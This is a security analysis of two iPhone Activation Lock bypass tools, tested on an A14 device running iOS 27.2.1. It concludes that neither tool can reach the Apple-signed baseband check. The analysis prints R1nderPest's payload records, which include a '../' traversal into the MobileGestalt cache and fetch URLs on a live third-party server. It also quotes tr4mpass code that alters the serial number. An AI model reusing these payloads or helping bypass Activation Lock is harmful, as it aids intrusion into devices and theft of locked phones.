# 10 — Layer 6 teardown: R1nderPest and tr4mpass

```
Scope:     R1nderPest-main123/R1nderPest-main   (Python client + remote service)
           tr4mpass-main/tr4mpass-main           (C, Path B for A12+)
Method:    full source read, live probe of the hardcoded service with synthetic
           identifiers, and dissection of the served artifacts. No device writes.
Target:    iPhone13,2 / A14 / iOS 27.2.1 (24B156), state Unactivated
Result:    neither tool attempts a layer-6 bypass. Both are clients for an
           artifact that does not exist for this device: a patched
           mobileactivationd, or a 27.2.1 payload from a third-party server.
```

This document answers one question: **which layer of the activation stack does each tool
actually attack, and can that attack be upgraded to work on A14 / 27.2.1?**

The six-layer model is in [07-ios-activation-notes.md](07-ios-activation-notes.md). Layer 6 is
the Apple-signed V2 baseband ticket bound to IMEI/MEID. On this phone the ticket material is
absent before activation: `SKeyStatus=0`, `SKeyHash` all zeros, `BasebandActivationTicketVersion`
V2 (`lab/device-info.json`).

A tool can only reach layer 6 in one of three ways:

| Route to layer 6 | What it needs | Available on A14 / 27.2.1? |
|---|---|---|
| A. Obtain Apple's signature | An Apple signing oracle, or the owner's account | No |
| B. Compromise the SEP | A SEP or boot-chain exploit for A14 | No public one |
| C. Remove the check | A patched `mobileactivationd` running on the device | No rootfs write path |

Every claim below is tested against that list.

---

## 1. R1nderPest — the client and the service

### 1.1 What the client does

`new_r1nderpest.py` is a PyQt5 wrapper around a five-step deployment:

| Step | Code | Action |
|---|---|---|
| 1 | `:1023-1043` | `GET http://194.99.21.156:8001//get2.php?prd=&guid=&sn=&ver=` with `curl -s -k` |
| 2 | `:1045-1064` | Pre-download all three stages to temp files (integrity check only) |
| 3 | `:1259-1281` | `pymobiledevice3 afc rm` then `afc push` the stage-3 file to `/Downloads/downloads.28.sqlitedb` |
| 4 | `:1289-1327` | Delete `iTunesMetadata.plist`, `asset.epub`, `.ext`, and the `/Downloads` `-wal`/`-shm`; reboot |
| 5 | `:1343-1360` | Copy `iTunesMetadata.plist` into `/Books`; reboot twice more |

The only host-side write into the phone is step 3. Everything else is choreography around it.
That matters: on this build the AFC write is the first hard failure, before the payload is ever
considered (see §1.7).

### 1.2 The service is alive, and it is version-keyed

Probed on 2026-12-07 with a **synthetic** serial (`LABPROBE0001`) and GUID, so no real device
identifier left the machine:

| `ver=` | HTTP | Body |
|---|---|---|
| `27.2.1` | 500 | `{"success":false,"error":"Plist not found"}` |
| `26.1` | 200 | three links + `debug` |
| `18.7.2` | 200 | three links |

The `debug` field is the important one:

```json
{"plist_used": "/home/R1nderpestNewServer/server/public/Maker/iPhone13-2/26.1/com.apple.MobileGestalt.plist",
 "plist_size": 10404}
```

The path is a **literal directory per product type and iOS version**. There is no 27.2.1
directory, so the service returns 500. The tool's own support table stops at 26.1 / 18.7.2, and
the server agrees.

### 1.3 The service does not generate per-device payloads

Two requests at `ver=26.1` with different serial/GUID pairs returned different URL paths:

```
identity A (sn=LABPROBE0001)  /firststp/c285212a3b049a74/  /2ndd/e0002fda56ed8e4e/  /last/f16709dbcdccc0e6/
identity B (sn=ZZTEST9999)    /firststp/7e7739123b0f893b/  /2ndd/1d6f2e8ea9d9a3a6/  /last/262ef7a120e1604a/
```

That looks like per-device generation. It is not. Downloading both sets and comparing:

- **Stage 1** (`fixedfile`, a ZIP): the stored `Caches/com.apple.MobileGestalt.plist` is
  **byte-identical** in both downloads (`sha256 4ab52842…`, 10 404 B). The only difference in the
  two archives is the DOS timestamp on the `mimetype` entry — the CRCs and both stored files are
  identical. The changing directory hash is obfuscation, not personalisation.
- **Stage 2** (`belliloveu.png`): one column differs, `ZURL`, because it points at the stage-1
  path for that request.
- **Stage 3** (`apllefuckedhhh.png`): two columns differ — `asset.url` (points at that request's
  stage-2 path) and `asset.local_path`, which contains the **caller-supplied GUID**.

So the server is a template engine with three substitutions: the request's stage-1 URL, the
request's stage-2 URL, and the GUID string. The payload — the MobileGestalt cache — is static.

Reproduce with `python lab/tools/r1nder_service_probe.py --compare`. It uses synthetic identifiers
and prints both inner hashes.

### 1.4 The stage-1 cache is for another build and region

The 78 `CacheExtra` values identify the payload precisely:

| Field | Value | Meaning |
|---|---|---|
| `mZfUC7qo4pURNhyMHZ62RQ` | `23B85` | iOS **26.1** build (released 2025-11-03, now unsigned) |
| `LeSRsiLoJCMhjn6nd6GWbQ` | `iBoot-13822.42.2` | iOS 26.1 iBoot |
| `zHeENZu+wbg7PUprwNwBWg` | `LL/A` | US region |
| `97JDvERpVwO+GHtthIh7hA` | `A2403` | US iPhone 12 model number |
| `5pYKlGnYYBzGvAlIU8RjEQ` | `t8101` | A14 — correct SoC |
| nine fields | `D53gAP` | hardware model, **matches** this phone |

The SoC and hardware model are right because the directory is keyed to `iPhone13-2`. The region
and model number are not: this phone reports `RegionInfo=KH/A` and `ModelNumber=MJNP3`. The
cache is a **US iPhone 12 on iOS 26.1**, packaged with a fixed `CacheUUID`
(`CEEA7316-5800-454A-AA6A-834513AAC59B`) and a fixed `CacheData` blob.

This is not a per-device cache. It is one canned cache, served to every `iPhone13,2` that asks
for 26.1.

### 1.5 The primitive: two download records and a traversal

The payload is a two-hop chain, not a single file drop.

**Stage 2** (`belliloveu.png`, a `BLDatabaseManager.sqlite`) carries one `ZBLDOWNLOADINFO` row:

```
ZSTATE      = 2
ZASSETPATH  = /private/var/mobile/Media/Books/asset.epub
ZURL        = http://194.99.21.156:8001/firststp/<hash>/fixedfile
ZDOWNLOADID = ../../../../../../private/var/containers/Shared/SystemGroup/
              systemgroup.com.apple.mobilegestaltcache/Library
```

**Stage 3** (`apllefuckedhhh.png`, a full `downloads.28.sqlitedb`, 16 tables) carries four `asset`
rows. Row 0 names where stage 2 goes; rows 1–3 fetch `badfile.plist` into the SQLite sidecars and
`iTunesMetadata.plist`:

```
asset.url        = http://194.99.21.156:8001/2ndd/<hash>/belliloveu.png
asset.local_path = /private/var/containers/Shared/SystemGroup/<GUID>/Documents/
                   BLDatabaseManager/BLDatabaseManager.sqlite

asset.url        = http://194.99.21.156:8001/badfile.plist      (rows 1-3)
asset.local_path = …/BLDatabaseManager.sqlite-shm
                   …/BLDatabaseManager.sqlite-wal
                   /private/var/mobile/Media/iTunes_Control/iTunes/iTunesMetadata.plist
```

`badfile.plist` is a 1 936 B iTunesMetadata document whose `asset-url` key is a second traversal
to the same MobileGestalt cache `Library`.

The sequence the tool expects:

1. Host writes **one** file — stage 3 — to `/Downloads/downloads.28.sqlitedb` over AFC.
2. The store download daemon reads the `asset` row, fetches stage 2, and writes it as the Books
   `BLDatabaseManager`.
3. The Books download daemon reads that new row, resolves `ZDOWNLOADID`'s six `..` segments to
   the MobileGestalt cache `Library`, fetches stage 1 and unpacks it there.
4. Stage 1's ZIP entries are `Caches/mimetype` and `Caches/com.apple.MobileGestalt.plist`, and
   the traversal ends at `Library`; together they compose the documented cache path,
   `…/systemgroup.com.apple.mobilegestaltcache/Library/Caches/com.apple.MobileGestalt.plist`.

The carrier is a free iBooks title (`ZCOLLECTIONTITLE = "Cartas de Amor a la Luna"`,
`salableAdamId=765107106`, `ZSTATE=2`), which is what makes the Books pipeline process the record
at all.

Steps 2–4 are performed by Apple's daemons, not by the tool. **The host-side exploit is one AFC
write; everything privileged is a plain-HTTP fetch the phone performs itself.**

Caveat: the exact field semantics are inferred from the record layout. The daemons are
closed-source and were not decompiled. What is certain is that the traversal string and the two
URLs are present in the payloads, and that the client expects the phone to act on them.

### 1.6 Layer 6 is never touched

The payload contains no activation record. It has no `FairPlayKeyData`, no `RKCData`, no
`SepNonce`, no `AccountToken`, no baseband ticket field, and no code that constructs one. It
replaces a **cache** that influences device configuration. Even a perfect execution leaves
`verify_activation_record` to demand the Apple signature it demands today.

### 1.7 Why it cannot run here

Four independent stops, any one of which is fatal:

1. **No 27.2.1 profile.** The service returns HTTP 500 `Plist not found` for `ver=27.2.1`.
   The tool stops at step 1.
2. **AFC writes are denied on every path the chain uses.** Measured 2026-12-07: `/Downloads`,
   `/Books`, and `/iTunes_Control/iTunes` all create the file, then terminate the connection on
   content write, leaving 0 bytes; `afc rm` returns `PERM_DENIED`. The gate is
   `__AFCActivationStateAllowsOperationOnPath` (`0xE800400A`). Writes 2, 4b and 6 all fail.
3. **The vector was already dead at 26.3.** tr4mpass's own field notes record AFC writes of
   `downloads.28.sqlitedb` being "written, not processed on 26.3"
   (`26.3-vulnerability.md:80`).
4. **Layer 6 is untouched** even if 1–3 were solved.

The write matrix and the full field map are in
[11-six-write-chain.md](11-six-write-chain.md).

Reachability is *not* a stop: the phone holds `192.0.2.108` on this LAN and answers on 62078
(re-checked 2026-12-07), so it could fetch the plain-HTTP stage URLs if the chain ever got that
far. The cache being for iOS 26.1 and a US unit is a fifth problem, but it is academic: the
chain never reaches the point where cache contents matter.

---

## 2. tr4mpass Path B — the call chain, and where it stops

### 2.1 The ten steps

`path_b_execute()` (`src/bypass/path_b.c:398`) is a linear sequence:

```
1  step_reboot_to_recovery    DFU abort, poll for recovery PID 0x1281      :88
2  step_manipulate_identity   setenv serial-number += " PWND:[checkm8]"     :161
3  step_reboot_to_normal      reboot, reconnect lockdownd                   :184
4  step_detect_signal         read carrier/signal state                     :255
5  session_get_info           CreateTunnel1SessionInfoRequest               :283
6  session_drm_handshake      build response locally (offline)              :292
7  session_create_activation_info  CreateActivationInfoWithSession          :302
8  record_build_a12 + session_activate                                      :327,335
9  deletescript                                                            :356
10 step_verify                activation_is_activated()                     :377
```

### 2.2 Step 2 is unreachable — a deterministic bug

Step 1 explicitly destroys the handle that step 2 requires:

```c
/* path_b.c:108-111 */
usb_dfu_close(dev->usb);
dev->usb         = NULL;
dev->is_dfu_mode = 0;
```

Step 2 then calls `path_b_manipulate_identity()`, whose first check is:

```c
/* path_b_identity.c:336-339 */
if (!dev->usb) {
    log_error("[path_b_id] No USB handle for DFU mode");
    return -1;
}
```

`path_b_execute` returns `-1` at `path_b.c:416-417`. This is not hardware-dependent: every run
aborts at step 2/10 before any activation call. The test suite does not catch it — it never drives
the module end to end, and it sets `dev->usb = fake_usb_handle()` before calling the identity
helper directly (`tests/integration/test_path_b_e2e.c:19-21,111`).

The guard also contradicts the file it lives in. `path_b_identity.c:107-109` documents that
recovery mode (`dev->usb == NULL`) is handled by libirecovery — and the branch at `:200-227`
does exactly that. The one state step 1 produces is the one state step 2 refuses.

### 2.3 Even with the guard removed, the write is inert

If `:336` were deleted, the recovery branch would run:

```c
irecv_setenv(client, "serial-number", "<serial> PWND:[checkm8]");   /* :281 */
irecv_saveenv(client);                                              /* :290 */
```

iBoot may accept that; it is an iBoot environment variable. But the serial that activation uses
is fused in the SEP and read from hardware by `lockdownd`/`mobileactivationd`. An iBoot env var
does not change it, is not consulted by either daemon, and does not survive the reboot that step
3 performs. The comment at `:236` ("The PWND marker in the serial is then visible to
mobileactivationd") is false.

### 2.4 Step 6 is not the Apple handshake — it is a local fabrication

The name suggests the online `drmHandshake`. It is not:

```c
/* session.c:168-201 */
*handshake_response = build_offline_handshake(dev, session_info);
```

`session_drm_handshake()` never opens a socket. The offline builder emits a plist with an empty
`FDRBlob`, an empty `SUInfo`, and echoes `HandshakeRequestMessage`. The source says what it
depends on, twice:

```
session.c:16-18   Stages 2, 4: construct responses locally (no apple.com calls).
                  Requires prior jailbreak (Path A) or identity manipulation (Path B)
                  so mobileactivationd accepts locally-crafted responses.
session.c:82      Offline: construct locally -- patched mobileactivationd accepts it.
session.c:101     FDRBlob: empty in offline mode -- patched daemon skips FDR check
```

"Patched `mobileactivationd`" is the whole trick. On a signed A12+ device, replacing that daemon
requires a rootfs write, which requires a boot-chain or kernel compromise. There is none for A14
on 27.2.1. The step-2 bug is therefore cosmetic: fix it and the flow reaches step 7, where the
real (unpatched) daemon rejects the fabricated handshake.

### 2.5 The record cannot pass layer 6, by the author's own admission

`record.c` sets the three SEP-bound fields to empty blobs:

```c
/* record.c:158-162 */  FairPlayKeyData  -- BLOCKED: requires SEP-level access.
/* record.c:219-223 */  RKCData          -- BLOCKED: requires SEP-level access.
/* record.c:226-230 */  SepNonce         -- BLOCKED: requires SEP-level access.
```

`signer.c` is not an Apple signer. `signer_generate_test_keypair()` calls
`EVP_PKEY_Q_keygen(NULL, NULL, "EC", "P-256")` (`:97`) — a fresh local key. `record.c` signs
`AccountTokenSignature` only if `$TR4MPASS_SIGNING_KEY` is set; otherwise the field is left empty
(`:50-82`). A signature from a key Apple has never seen is not a credential.

### 2.6 The only honest path still ends at Apple

`main.c:336-373` has `--activate-only`, which is a plain Albert client:

```
session_get_info → session_drm_handshake_online → session_create_activation_info
                 → session_device_activation_online → session_activate
```

That is the standard activation flow every iPhone runs. It is not a bypass. Measured on this
phone on 2026-12-07 (`lab/tools/albert_probe.py`):

| Stage | Result |
|---|---|
| 1 `CreateTunnel1SessionInfoRequest` | OK — 46 KB, `CollectionBlob` + `HandshakeRequestMessage` + UDID |
| 2 `POST /drmHandshake` | HTTP 200 — 1 352 B, `FDRBlob`, `SUInfo`, `serverKP` |
| 3 `CreateTunnel1ActivationInfoRequest` | OK — `FairPlayCertChain`, `RKCertification`, `ActivationRandomness` |
| 4 `POST /deviceActivation` | HTTP 200, 43 360 B, `application/x-buddyml` — a Setup Assistant document |

The DRM session is **not** refused on a locked device, contrary to the 26.3 note. Apple completes
the handshake and signs an activation-info structure; then it declines to issue an activation
record and returns UI instead. That is the real gate, and it is Apple's decision, not a local
check. The earlier locally built record failed later still, at `Invalid IMEI/MEID.`

`--probe-albert` is the safe subset: it stops after `drmHandshake` and never posts to
`deviceActivation` (`main.c:328-329`, `session_online.c:267`). It duplicates
`lab/tools/albert_probe.py`, which we already have.

### 2.7 The project's own field notes — and where they differ

`26.3-vulnerability.md` is the most useful file in either repository. Measured on iPad8,10 (A12Z)
/ iOS 26.3:

- The nonce check happens **before** certificate validation (`:50-53`, `:64`, `:152-153`), so a
  stronger record does not help until the nonce is satisfied. On this phone the randomness *is*
  available (stage 3 above); the record then failed at `Invalid IMEI/MEID.`, i.e. at layer 6.
- Factory activation commands were removed; six remain (`:39-47`).
- AFC writes of `downloads.28.sqlitedb` are "written, not processed" (`:80`).
- All ten vectors in its activation table failed (`:60-71`), and 25 of 27 lockdown flags were set
  and verified persistent without changing the state (`:86`).

One 26.3 claim does not reproduce on 27.2.1: `:52-53` says the DRM session refuses to establish
on an iCloud-locked device. Here the handshake returns HTTP 200 with a real `FDRBlob` and
`serverKP`. The refusal happens one stage later, at `deviceActivation`.

It also contains an internal contradiction worth noting: `DeactivateRequest` is listed as removed
at `:33` and as one of the six remaining commands at `:47`. Trust the individual results, not the
summary tables.

---

## 3. Where each tool sits relative to the six layers

| Layer | R1nderPest | tr4mpass Path B |
|---|---|---|
| 1 service surface | uses AFC + lockdownd; both available | uses mobileactivationd; 6 commands only |
| 2 `Options` gate | not used | assumed to pass; not addressed |
| 3 randomness | not used | tries to sidestep via offline handshake; daemon still enforces the nonce |
| 4 certificate chain | not used | not addressed; record built locally |
| 5 record structure | writes a Books DB, not a record | builds a structurally plausible record |
| 6 baseband ticket | **not addressed** | **explicitly BLOCKED** in `record.c` comments |

Neither tool writes a single line of code that produces, requests, or validates a baseband
ticket. One attacks device configuration; the other attacks the daemon. Layer 6 is orthogonal to
both.

---

## 4. What "upgrading" either tool would actually require

### 4.1 Fixes that are possible, and what they buy

| Fix | Effort | Result |
|---|---|---|
| Remove the `dev->usb` guard at `path_b_identity.c:336` | trivial | flow reaches step 7, then the real daemon rejects the fabricated handshake |
| Use `session_drm_handshake_online` in Path B | small | identical to `--activate-only`; already measured to fail at layer 6 |
| Serve a 27.2.1 MobileGestalt cache | server-side | still requires AFC write, which this build denies, and still does not touch layer 6 |
| Fix the deletion/reboot order in R1nderPest | trivial | no effect; the write that matters is denied |

None of these is a bypass. They move the failure from "aborts early" to "rejected later".

### 4.2 The ingredient that cannot be coded around

To pass layer 6 you need one of the three routes from the table at the top. Concretely:

- **Apple's signature.** The ticket is produced by Apple over the device's IMEI/MEID with Apple's
  key. Local code cannot mint it. This is not a missing function in these repositories; it is the
  security property of the protocol.
- **SEP compromise.** The SEP is a separate core with its own BootROM and its own boot chain. A14
  has no public SEP exploit, and checkm8 stops at A11. Nothing in the 2026 CVE wave reviewed in
  [09-ios27-advisory-landscape.md](09-ios27-advisory-landscape.md) is an SEP or boot-chain bug;
  all nine 27.2.1 fixes are userland memory-safety or logic issues.
- **Patched daemon.** Requires a persistent rootfs write. AFC is gated by activation state, and
  there is no kernel or boot-chain primitive to escalate with.

That is why "this repo is active on GitHub" does not change the answer. Activity is not a
vulnerability. Both projects are maintained clients for artifacts — a patched daemon, or a
server-built payload — that do not exist for A14 / 27.2.1.

### 4.3 What would actually have to be true

For either tool to work on this phone, one of these would have to ship first:

1. A public A14 BootROM or SEP exploit (would also make checkm8-style ramdisk work).
2. A kernel or SEP exploit that permits a persistent rootfs write on 27.2.1.
3. A signing or ticket-issuance flaw in Apple's activation service.
4. A new device-side file-processing bug in `bookassetd` **plus** an AFC write primitive **plus**
   an Apple-signed ticket path — i.e. all of layer 6 again.

None of the four exists in these repositories, and none is implied by their commit activity.

---

## 5. Verdict

| Question | R1nderPest | tr4mpass Path B |
|---|---|---|
| Does it attempt a layer-6 bypass? | No | No |
| Does it contain a working exploit for a signed A12+ device? | No | No |
| Can it run at all on this phone today? | No — server returns 500 for 27.2.1; AFC write denied | No — aborts at step 2/10 by construction |
| Would a code fix make it work? | No | No — it would then be rejected at step 7/8 |
| What is missing? | A 27.2.1 payload, AFC write access, and a ticket | A patched daemon, an SEP compromise, and a ticket |

Neither repository is a candidate for an "upgrade". They document two historical attacks —
device configuration via a Books download record, and daemon substitution — and both stop short
of the one check that defines Activation Lock on A12 and newer.

The live evidence for every device-side claim in this document is in `lab/`:
`lab/device-info.json`, `lab/snapshots/`, `lab/payloads/r1nderpest-26.1/`, and
`lab/payloads/r1nderpest-26.1-alt/`. The service probe did not transmit any real device
identifier.
